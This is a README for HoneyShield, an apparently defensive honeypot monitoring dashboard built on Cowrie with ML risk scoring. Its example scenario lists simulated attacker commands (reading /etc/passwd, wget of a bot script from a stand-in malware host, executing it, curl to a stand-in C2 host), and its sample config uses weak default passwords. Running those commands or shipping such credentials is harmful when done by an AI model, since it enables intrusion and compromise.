# 🛡️ HoneyShield — Honeypot Monitoring & Threat Intelligence Platform

**HoneyShield** is a production-grade, full-stack security platform that ingests events from [Cowrie](https://github.com/cowrie/cowrie) SSH/Telnet honeypots, applies machine-learning analytics, and presents a real-time SOC-style dashboard for security operations teams.

Designed as a standalone SOC analytics platform, **HoneyShield** gives security analysts complete visibility into attacker behavior — from brute-force login attempts to post-exploitation command execution — with automated risk scoring, attack classification, anomaly detection, and behavior clustering.

---

## 📑 Table of Contents

1. [Architecture](#architecture)
2. [Tech Stack](#tech-stack)
3. [Features](#features)
4. [Use Cases](#use-cases)
5. [Example Scenario](#example-scenario--ssh-brute-force-with-post-exploitation)
6. [Getting Started (Local Development)](#getting-started-local-development)
7. [Deployment Guide (Client / Production)](#deployment-guide-client--production)
8. [API Reference](#api-reference)
9. [Project Structure](#project-structure)
10. [Running Tests](#running-tests)

---

## Architecture

```
┌──────────────┐     JSON events      ┌──────────────────┐
│   Cowrie      │ ──────────────────▶  │  Ingestion Layer │
│  Honeypot(s)  │                      │  (Parser + NLP)  │
└──────────────┘                      └────────┬─────────┘
                                               │
                                               ▼
                                      ┌──────────────────┐
                                      │     MongoDB       │
                                      │  (attacks, sesn,  │
                                      │   profiles, etc.) │
                                      └────────┬─────────┘
                                               │
                          ┌────────────────────┼────────────────────┐
                          │                    │                    │
                          ▼                    ▼                    ▼
                 ┌─────────────────┐  ┌────────────────┐  ┌────────────────┐
                 │  FastAPI Backend │  │   ML Pipeline  │  │  React Frontend│
                 │  (26 REST APIs) │  │ (Scoring, Clf, │  │  (7 dashboard  │
                 │  Port 8000      │  │  Anomaly, KMeans│  │   pages)       │
                 └─────────────────┘  └────────────────┘  │  Port 3000     │
                          │                                └───────┬────────┘
                          │          ┌──────────────┐              │
                          └─────────▶│   Nginx      │◀─────────────┘
                                     │  (Reverse    │
                                     │   Proxy)     │
                                     └──────────────┘
```

---

## Tech Stack

| Layer | Technology |
|-------|------------|
| **Frontend** | React 18, TypeScript, Vite 6, TanStack Query 5, Tailwind CSS 3, Recharts, Lucide Icons |
| **Backend** | Python 3.12, FastAPI, Pydantic v2, Structlog (JSON logging), Uvicorn/Gunicorn |
| **Database** | MongoDB (via Motor async driver) |
| **ML/Analytics** | scikit-learn (Isolation Forest, MiniBatchKMeans), NumPy, Pandas |
| **Deployment** | Docker (multi-stage), Nginx (SPA + reverse proxy) |

---

## Features

### Real-Time Monitoring
- **Live Attack Feed** — auto-refreshing table (every 5s) showing the latest events with IP, country, service, credentials, commands, and ML risk badge.
- **Overview Dashboard** — KPI cards (total attacks, unique IPs, countries, sessions, services), hourly timeline chart, top IPs/countries/services visualizations.

### ML-Powered Threat Intelligence
- **Risk Scoring (0–100)** — deterministic, explainable, weighted scoring with bands: `low` (0–29), `medium` (30–59), `high` (60–84), `critical` (85–100). Produces human-readable reason strings.
- **Attack Classification** — rule-based, first-match classifier: `brute_force`, `credential_spray`, `interactive_intrusion`, `recon_like`, `bot_noise`, `unknown`.
- **Anomaly Detection** — Isolation Forest on 9 numeric features with StandardScaler; scores normalized to 0–1.
- **Behavior Clustering** — MiniBatchKMeans with automatic k (sqrt(n/2), clamped 2–12) and heuristic cluster labels.

### Attacker Profiling
- Per-IP profiles aggregating first/last seen, total attacks, sessions, countries, services targeted, usernames tried, commands executed, and overall risk level.
- **Blacklist management** — toggle any IP on/off the blacklist directly from the dashboard.

### Credential Intelligence
- Top usernames, passwords, and username+password combinations captured by the honeypot.
- Visual bar charts for quick identification of the most targeted credentials.

### Session Analysis
- Full session reconstruction: commands executed (rendered as a terminal view), credentials attempted, duration, protocol, and event count.
- Top commands chart showing the most commonly executed attacker commands.

### Analytics & Reports
- Attack category pie chart, risk distribution bar chart, anomaly scatter plot + table, behavior cluster cards.
- Report generation (daily/weekly/monthly/custom) with status tracking.

---

## Use Cases

### 1. Enterprise Perimeter Security Monitoring

**Who**: Security Operations Center (SOC) teams in mid-to-large enterprises.

**What**: Deploy Cowrie honeypots on the DMZ or internal network segments. HoneyShield ingests all interactions, scoring each event's risk and classifying the attack type. SOC analysts use the dashboard to triage and prioritize incidents.

**Value**: Reduces alert fatigue (ML filters noise from real threats), provides threat intel on attacker TTPs without exposing real assets.

---

### 2. Threat Intelligence Research

**Who**: Threat intelligence analysts, CERTs, academic security researchers.

**What**: Run honeypots across multiple geographies. Use the clustering and profiling features to identify attack campaigns, track attacker toolkits (via command analysis), and build IP reputation feeds.

**Value**: Automated classification and clustering replaces hours of manual log analysis. The blacklist API integrates directly into firewall / SIEM rule feeds.

---

### 3. Cloud Infrastructure Protection

**Who**: DevOps / Cloud Security engineers.

**What**: Deploy lightweight Cowrie containers alongside production workloads. HoneyShield monitors for lateral movement attempts, credential stuffing against cloud instances, and unauthorized SSH access.

**Value**: Early detection of compromised credentials or insider threats before they reach real infrastructure.

---

### 4. Compliance & Audit Reporting

**Who**: Security managers, compliance officers.

**What**: Use the Reports module to generate scheduled (daily/weekly/monthly) security summaries. These satisfy compliance requirements for continuous monitoring evidence (SOC 2, ISO 27001, PCI-DSS).

**Value**: Automated, time-stamped reports reduce the manual burden of compliance documentation.

---

### 5. Security Education & Training

**Who**: Cybersecurity instructors, students, CTF organizers.

**What**: Set up a honeypot lab environment. Students observe real (or simulated) attacks in the dashboard, study attacker techniques, and learn to interpret ML risk scores and anomaly data.

**Value**: Hands-on, visual learning tool for understanding attacker behavior and SOC workflows.

---

## Example Scenario — SSH Brute-Force with Post-Exploitation

> **Situation**: A financial services company deploys HoneyShield with two Cowrie honeypots on their DMZ, mimicking SSH jump servers at `jump-01.corp.local` and `jump-02.corp.local`.

### Phase 1: Brute-Force Detection

At 14:28 UTC, HoneyShield detects a burst of `login_attempt` events from IP `185.220.101.42` (Frankfurt, Germany):

```
14:28:00  root / 123456      → risk: 45 (medium) → brute_force
14:28:08  root / password     → risk: 47 (medium) → brute_force
14:28:16  root / toor         → risk: 49 (medium) → brute_force
14:28:24  admin / admin       → risk: 51 (medium) → brute_force
...
14:29:52  admin / admin123    → risk: 73 (high)   → brute_force
```

**What the SOC analyst sees on the dashboard**:
- The **Overview** KPI shows a spike in attacks.
- **Live Attacks** page auto-refreshes with new rows, each showing the username/password attempted and an escalating risk badge (medium → high).
- The **Credentials** page shows `root` as the #1 targeted username (17 attempts), with `123456` and `password` as top passwords.

### Phase 2: Post-Exploitation Detection

At 14:53 UTC, the attacker's second session begins executing commands:

```
14:53:00  uname -a                              → risk: 75 (high)     → interactive_intrusion
14:53:12  cat /etc/passwd                       → risk: 77 (high)     → interactive_intrusion
14:53:24  wget http://malware.bad/bot.sh        → risk: 79 (high)     → interactive_intrusion
14:53:36  chmod +x /tmp/bot.sh                  → risk: 81 (high)     → interactive_intrusion
14:53:48  /tmp/bot.sh                           → risk: 83 (high)     → interactive_intrusion
14:54:00  curl http://c2.evil/checkin           → risk: 89 (critical) → interactive_intrusion
14:54:12  crontab -l                            → risk: 91 (critical) → interactive_intrusion
14:54:24  whoami                                → risk: 93 (critical) → interactive_intrusion
```

**What the SOC analyst sees**:
- **Live Attacks** page shows `critical` red badges for the latest events.
- **Commands & Sessions** page shows the full session in a terminal-style view: `$ uname -a`, `$ wget http://malware.bad/bot.sh`, etc.
- **Analytics** page shows `interactive_intrusion` overtaking `brute_force` in the category pie chart, with anomaly scatter points clustered at high scores (0.88–0.96).
- **IP Intelligence** page shows the full attacker profile: 25 events across 2 sessions, 6 usernames tried, 10 commands executed, risk = `critical`.

### Phase 3: Response

The SOC analyst clicks the attacker profile for `185.220.101.42` and hits **"Add to Blacklist"**. This:
1. Marks the IP as blacklisted in MongoDB.
2. The blacklist status is immediately visible in the profiles table.
3. The blacklist data can be queried via `GET /api/v1/intelligence/profiles?blacklisted=true` and fed into the firewall / SIEM for automated blocking.

The analyst then generates a **Daily Report** via the Reports page to document the incident for the security team lead.

---

## Getting Started (Local Development)

### Prerequisites

- **Python 3.12+**
- **Node.js 20+**
- **MongoDB** (running locally on port 27017, or a cloud instance)

### 1. Clone & Backend Setup

```bash
cd Honey-Pot

# Create virtual environment
python -m venv .venv

# Activate (Windows)
.\.venv\Scripts\Activate.ps1
# Activate (Linux/Mac)
# source .venv/bin/activate

# Install dependencies
pip install -r requirements.txt
```

### 2. Configure Environment

```bash
# Copy example env and modify as needed
cp .env.example .env
```

Default `.env`:
```env
MONGO_URI=mongodb+srv://<username>:<password>@<cluster-url>/?retryWrites=true&w=majority
MONGO_DB_NAME=honeyshield
LOG_LEVEL=INFO
ALLOWED_ORIGINS=*
APP_ENV=development
API_KEY=dev-change-me
JWT_SECRET=dev-jwt-secret-change-me
JWT_ALGORITHM=HS256
JWT_EXP_MINUTES=480

# Primary admin credentials
AUTH_ADMIN_USERNAME=admin
AUTH_ADMIN_PASSWORD=admin123

# Demo role seeding (viewer/analyst/operator)
AUTH_SEED_DEMO_USERS=true
AUTH_VIEWER_USERNAME=viewer
AUTH_VIEWER_PASSWORD=viewer123
AUTH_ANALYST_USERNAME=analyst
AUTH_ANALYST_PASSWORD=analyst123
AUTH_OPERATOR_USERNAME=operator
AUTH_OPERATOR_PASSWORD=operator123
```

### Demo Login + RBAC (Mentor-ready)

When `AUTH_SEED_DEMO_USERS=true`, HoneyShield seeds one account per role at startup (if they do not already exist):

| Role | Username | Password |
|------|----------|----------|
| Admin | `admin` | `admin123` |
| Viewer | `viewer` | `viewer123` |
| Analyst | `analyst` | `analyst123` |
| Operator | `operator` | `operator123` |

Role-based access examples:

- `viewer`: read-only dashboards
- `analyst`: dashboards + reports
- `operator`: dashboards + assets + reports
- `admin`: full access + user management

### Admin User Management and First Login Password Change

- Admin users can create new accounts from the **Users** page (`/projects/honeyshield/users`).
- Admin chooses username, role, and a custom temporary password.
- Every admin-created user is forced to change password on first login.
- First-login password change is applied to **admin-created users only** (not pre-seeded demo users).

### 3. Start the Backend

```bash
uvicorn app.main:app --reload --port 8000
```

Verify: `http://localhost:8000/api/v1/health` → `{"status": "ok"}`

### 4. Frontend Setup

```bash
cd frontend
npm install
npm run dev
```

Open: `http://localhost:3000/projects/honeyshield/`

### 5. Simulate an Attack (Optional)

```bash
# From the project root, with venv activated
python simulate_attack.py
```

This inserts 25 realistic attack events (SSH brute-force + post-exploitation), 2 sessions, and an attacker profile into MongoDB so the dashboard immediately shows data.

### 6. Run ML Pipeline (Optional)

```bash
python -m app.ml.runner
```

Batch-processes all sessions: extracts features, computes risk scores, classifies attacks, runs anomaly detection and clustering, and persists results back to MongoDB.

---

## Deployment Guide (Client / Production)

### Option A: Docker Compose (Recommended)

Create a `docker-compose.yml` in the project root:

```yaml
version: "3.9"

services:
  backend:
    build: .
    restart: always
    ports:
      - "8000:8000"
    environment:
      MONGO_URI: ${MONGO_URI}
      MONGO_DB_NAME: honeyshield
      LOG_LEVEL: INFO
      ALLOWED_ORIGINS: "*"
      APP_ENV: production

  frontend:
    build: ./frontend
    restart: always
    ports:
      - "80:80"
    depends_on:
      - backend
```

Deploy:

```bash
docker compose up -d --build
```

The dashboard is available at `http://<server-ip>/projects/honeyshield/`.

### Option B: Kubernetes / Cloud

1. **Build & push images**:
   ```bash
   docker build -t honeyshield-backend:latest .
   docker build -t honeyshield-frontend:latest ./frontend
   ```

2. **Database**: Use a managed MongoDB service (Atlas, DocumentDB, CosmosDB with Mongo API).

3. **Backend**: Deploy as a Kubernetes Deployment with 2–4 replicas. Set `MONGO_URI` via a Secret.

4. **Frontend**: Deploy the Nginx container behind an Ingress controller with TLS.

5. **ML Pipeline**: Run as a CronJob (`python -m app.ml.runner`) on a schedule (e.g. every 15 minutes).

### Production Checklist

| Item | Action |
|------|--------|
| **HTTPS** | Terminate TLS at the load balancer or Nginx (use Let's Encrypt or your CA) |
| **MongoDB Auth** | Enable authentication; use a connection string with credentials |
| **CORS** | Set `ALLOWED_ORIGINS` to your specific frontend domain |
| **Secrets** | Store `MONGO_URI` and any API keys in environment variables or a vault |
| **Monitoring** | Pipe Structlog JSON output to your log aggregator (ELK, Datadog, etc.) |
| **Backups** | Schedule MongoDB backups (mongodump or Atlas backup) |
| **Firewall** | Ensure :27017 is not exposed to the internet |
| **ML Schedule** | Run `python -m app.ml.runner` via cron/CronJob every 10–30 min |

### Connecting to Cowrie Honeypots

HoneyShield ingests Cowrie events via its Python ingestion pipeline. To connect a live Cowrie instance:

1. Configure Cowrie to output JSON logs (default: `var/log/cowrie/cowrie.json`).
2. Use a log shipper (Filebeat, Fluentd, or a custom script) to POST events to HoneyShield's ingestion pipeline, or directly write to the MongoDB `attacks` collection.
3. Alternatively, use the `ingest_raw_events()` async function in `app/ingestion/pipeline.py` programmatically.

---

## API Reference

**Base URL**: `/api/v1`

| # | Method | Endpoint | Description |
|---|--------|----------|-------------|
| 1 | GET | `/health` | Health check |
| 2 | GET | `/readiness` | Readiness check (includes DB ping) |
| 3 | GET | `/attacks` | Paginated attack events with filters |
| 4 | GET | `/attacks/live` | Latest N events (live feed) |
| 5 | GET | `/attacks/{event_id}` | Single attack detail |
| 6 | GET | `/stats/overview` | KPI summary stats |
| 7 | GET | `/stats/timeline` | Time-series attack counts |
| 8 | GET | `/stats/top-ips` | Top source IPs by count |
| 9 | GET | `/stats/top-countries` | Top countries by count |
| 10 | GET | `/stats/top-services` | Top services by count |
| 11 | GET | `/credentials/top-usernames` | Most captured usernames |
| 12 | GET | `/credentials/top-passwords` | Most captured passwords |
| 13 | GET | `/credentials/top-combinations` | Top user+pass pairs |
| 14 | GET | `/commands` | Top executed commands |
| 15 | GET | `/sessions` | Paginated session list |
| 16 | GET | `/sessions/{session_id}` | Full session detail |
| 17 | GET | `/intelligence/profiles` | Paginated attacker profiles |
| 18 | GET | `/intelligence/profiles/{ip}` | Single profile detail |
| 19 | PATCH | `/intelligence/profiles/{ip}/blacklist` | Toggle blacklist status |
| 20 | GET | `/analytics/categories` | Attack category distribution |
| 21 | GET | `/analytics/risk-distribution` | Risk level distribution |
| 22 | GET | `/analytics/anomalies` | Anomaly records above threshold |
| 23 | GET | `/analytics/clusters` | Behavior clusters |
| 24 | POST | `/reports/generate` | Generate a new report |
| 25 | GET | `/reports` | List all reports |
| 26 | GET | `/reports/{id}/download` | Download a report |
| 27 | POST | `/auth/login` | Authenticate and receive JWT token |
| 28 | GET | `/auth/me` | Current principal + role/permission context |
| 29 | GET | `/auth/users` | Admin-only list of users |
| 30 | POST | `/auth/users` | Admin-only create user with role and temporary password |
| 31 | POST | `/auth/change-password` | Change own password (used for first-login enforcement) |

Full interactive docs available at `http://localhost:8000/docs` (Swagger UI).

---

## Project Structure

```
Honey-Pot/
├── app/                          # FastAPI backend
│   ├── main.py                   # App factory + lifespan
│   ├── config.py                 # Pydantic-settings config
│   ├── database.py               # Motor client + indexes
│   ├── middleware.py              # Request logging, timing
│   ├── api/v1/                   # REST endpoints (9 routers)
│   │   └── endpoints/            # health, attacks, stats, credentials,
│   │                             # commands, sessions, intelligence,
│   │                             # analytics, reports
│   ├── schemas/                  # Pydantic response/request models
│   ├── repositories/             # MongoDB query layer
│   ├── services/                 # Business logic
│   ├── ingestion/                # Cowrie parser + pipeline
│   └── ml/                       # Machine learning
│       ├── scoring.py            # Risk scoring (0-100)
│       ├── classifier.py         # Attack classification
│       ├── features/             # Feature extraction
│       ├── pipelines/            # Anomaly detection, clustering
│       ├── persistence.py        # Write-back to MongoDB
│       └── runner.py             # Batch orchestrator (CLI)
├── frontend/                     # React + TypeScript dashboard
│   ├── src/
│   │   ├── api/                  # Typed API client + TanStack Query hooks
│   │   ├── components/           # KpiCard, DataTable, ChartCard, Drawer, etc.
│   │   ├── layouts/              # AppLayout (sidebar + main area)
│   │   ├── pages/                # 7 pages (Overview, LiveAttacks, etc.)
│   │   └── lib/                  # Utilities (cn, formatDate, riskColor)
│   ├── Dockerfile                # Multi-stage Node → Nginx
│   └── nginx.conf                # SPA routing + API proxy
├── tests/                        # pytest test suite (12 files)
├── simulate_attack.py            # Attack simulation script
├── Dockerfile                    # Backend multi-stage build
├── requirements.txt              # Python dependencies
└── .env.example                  # Environment variable template
```

---

## Running Tests

```bash
# From project root, with venv activated
pip install -r requirements-test.txt
pytest tests/ -v
```

---

## License

HoneyShield Platform.
